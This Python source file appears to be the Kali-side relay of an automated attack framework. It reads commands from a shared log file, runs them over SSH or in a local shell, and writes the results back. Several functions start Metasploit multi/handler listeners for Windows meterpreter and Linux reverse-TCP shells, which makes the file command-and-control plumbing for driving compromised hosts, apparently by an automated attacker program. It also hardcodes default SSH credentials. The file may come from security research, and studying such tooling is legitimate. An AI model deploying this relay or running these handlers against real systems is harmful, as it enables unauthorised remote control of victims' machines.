import os
import sys
import re
import platform
import urllib
from pathlib import Path
import json
import time
import paramiko
import string


class Agent:
    def __init__(self):
        self.name = 'Smith'
        self.printable = set(string.printable)

    def act(self, channel):
        obs = ''
        print("command execute:",  self.proposed_command + "\n")
        channel.send(self.proposed_command + "\n")
        try:
            while True:
                if channel.recv_ready():
                    output = channel.recv(1024)
                    obs += output.decode()
                    print("output: ", output.decode())
                else:
                    time.sleep(0.5)
                    if not(channel.recv_ready()):
                        break
        except Exception as e:
            print(e)
            obs += '\n' + e
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response = {
            "command_type": self.proposed_command_type,
            "command": self.proposed_command,
            "obs": obs
        }
        return channel, response

    def c2_server_reset_msf(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "msfconsole -q",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        return channel, response

    def c2_server_reset_linux(self, ATTACK_IP='localhost'):
        # start a c2 server
        # NOTE: LHOST below must match the Kali attacker IP for whichever task
        # you're running (see that task's objective in task_list.json) - edit
        # before switching tasks, same as MODEL/task_name in autoattacker.py.
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q -x 'use multi/handler; set payload linux/x64/shell/reverse_tcp; set LHOST 192.169.101.2; set LPORT 4444; run;'\n\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        return channel, response

    def c2_server_reset(self, ATTACK_IP='localhost'):
        # start a c2 server
        # NOTE: LHOST below must match the Kali attacker IP for whichever task
        # you're running (see that task's objective in task_list.json) - edit
        # before switching tasks, same as MODEL/task_name in autoattacker.py.
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q -x 'use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.169.101.2; set LPORT 4444; run;'\n\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        return channel, response

    def channel_build(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        return channel

    def channel_close(self, channel):
        channel.send("exit\nexit\n")
        try:
            while True:
                if channel.recv_ready():
                    output = channel.recv(1024)
                    print("output: ", output.decode())
                else:
                    time.sleep(0.5)
                    if not(channel.recv_ready()):
                        break
        except Exception as e:
            print(e)
        channel.close()
        return

    def check_channel(self, channel):
        try:
            while True:
                command = input('$ ')
                if command == 'e':
                    break
                channel.send(command + "\n")
                while True:
                    if channel.recv_ready():
                        output = channel.recv(1024)
                        print(output.decode())
                    else:
                        time.sleep(0.5)
                        if not(channel.recv_ready()):
                            break
        except Exception as e:
            print(e)
            channel.close()
        return channel

    def execute_local(self):
        """Execute command locally on Kali (not through victim channel) - used
        for --osl telemetry-collection commands sent by kali_communicator.py."""
        import subprocess
        import tempfile
        obs = ''
        print(f"[LOCAL] Executing on Kali: {self.proposed_command[:100]}")

        try:
            # For complex multi-line commands, write to temp script first
            if len(self.proposed_command) > 200 or '\n' in self.proposed_command:
                with tempfile.NamedTemporaryFile(mode='w', suffix='.sh', delete=False) as f:
                    f.write("#!/bin/bash\n")
                    f.write(self.proposed_command)
                    script_path = f.name

                subprocess.run(['chmod', '+x', script_path], check=True)
                result = subprocess.run(
                    ['bash', script_path],
                    capture_output=True,
                    text=True,
                    timeout=30
                )
                subprocess.run(['rm', script_path])
            else:
                result = subprocess.run(
                    self.proposed_command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=30
                )

            obs = result.stdout + result.stderr
            print(f"[LOCAL] Output: {obs[:200]}")
        except Exception as e:
            obs = f"Error executing local command: {str(e)}"
            print(f"[LOCAL] Error: {e}")

        response = {
            "command_type": self.proposed_command_type,
            "command": self.proposed_command,
            "obs": obs
        }
        return response

    def get_status(self, file_path):
        while True:
            time.sleep(1)
            with open(file_path, 'rb') as f:
                try:  # catch OSError in case of a one line file
                    f.seek(-2, os.SEEK_END)
                    while f.read(1) != b'\n':
                        f.seek(-2, os.SEEK_CUR)
                except OSError:
                    f.seek(0)
                last_line = f.readline().decode()
            data = json.loads(last_line)
            if ((data['command_type'] == 'execute_shell') & (data['type'] == 'order') ) | (data['type'] == 'reset')| (data['type'] == 'reset_msf')| (data['type'] == 'reset_linux') | (data['type'] == 'kali_logging'):
                self.data_type = data['type']
                self.proposed_command = data['command'].replace('\\n', '\n')
                if data['type'] != 'kali_logging':
                    # Splitting on ';' is only meant for single-line interactive
                    # shell "order" commands (channel.send() one line at a time).
                    # kali_logging carries a full multi-line bash script - blindly
                    # replacing every ';' in it (loop/case/awk statement separators
                    # included) would corrupt its syntax.
                    self.proposed_command = self.proposed_command.replace(';', '\n')
                if self.proposed_command.startswith("dir"):
                    self.proposed_command = self.proposed_command.replace('\\\\', '\\')
                if self.proposed_command.startswith("upload"):
                    self.proposed_command = self.proposed_command.replace('\\', '\\\\')
                self.proposed_command_type = data['command_type']
                return True


if __name__ == "__main__":
    agent = Agent()
    print("Start the Agent!")
    # Shared file both this script and autoattacker.py's ORDER_FILE_PATH point at
    # (a Hyper-V shared folder in the original setup) - edit to your own path.
    file_path = '/home/kali/shared-drives/<DRIVE>:/<path-to-autoattacker-parent-dir>/autoattacker/Log_io/test.txt'
    channel = agent.channel_build()
    while True:
        try:
            if agent.get_status(file_path):
                if agent.data_type == 'order':
                    channel, response = agent.act(channel)
                    record = {
                        "type": "status", # order or status
                        "obs": response['obs'].replace("\\\\", "\\"),
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset()
                    record = {
                        "type": "status", # order or status
                        "obs": response['obs'].replace("\\\\", "\\"),
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset_msf':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset_msf()
                    record = {
                        "type": "status", # order or status
                        "obs": response['obs'].replace("\\\\", "\\"),
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset_linux':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset_linux()
                    record = {
                        "type": "status", # order or status
                        "obs": response['obs'].replace("\\\\", "\\"),
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'kali_logging':
                    # Execute logging command locally on Kali (only sent when
                    # autoattacker.py is run with --osl)
                    print("[KALI_LOGGING] Executing local logging command")
                    response = agent.execute_local()
                    record = {
                        "type": "status",
                        "obs": response['obs'],
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                record = json.dumps(record)
                with open(file_path, 'a+') as f:
                    f.write('\n' + str(record))

        except Exception as e:
            print(e)
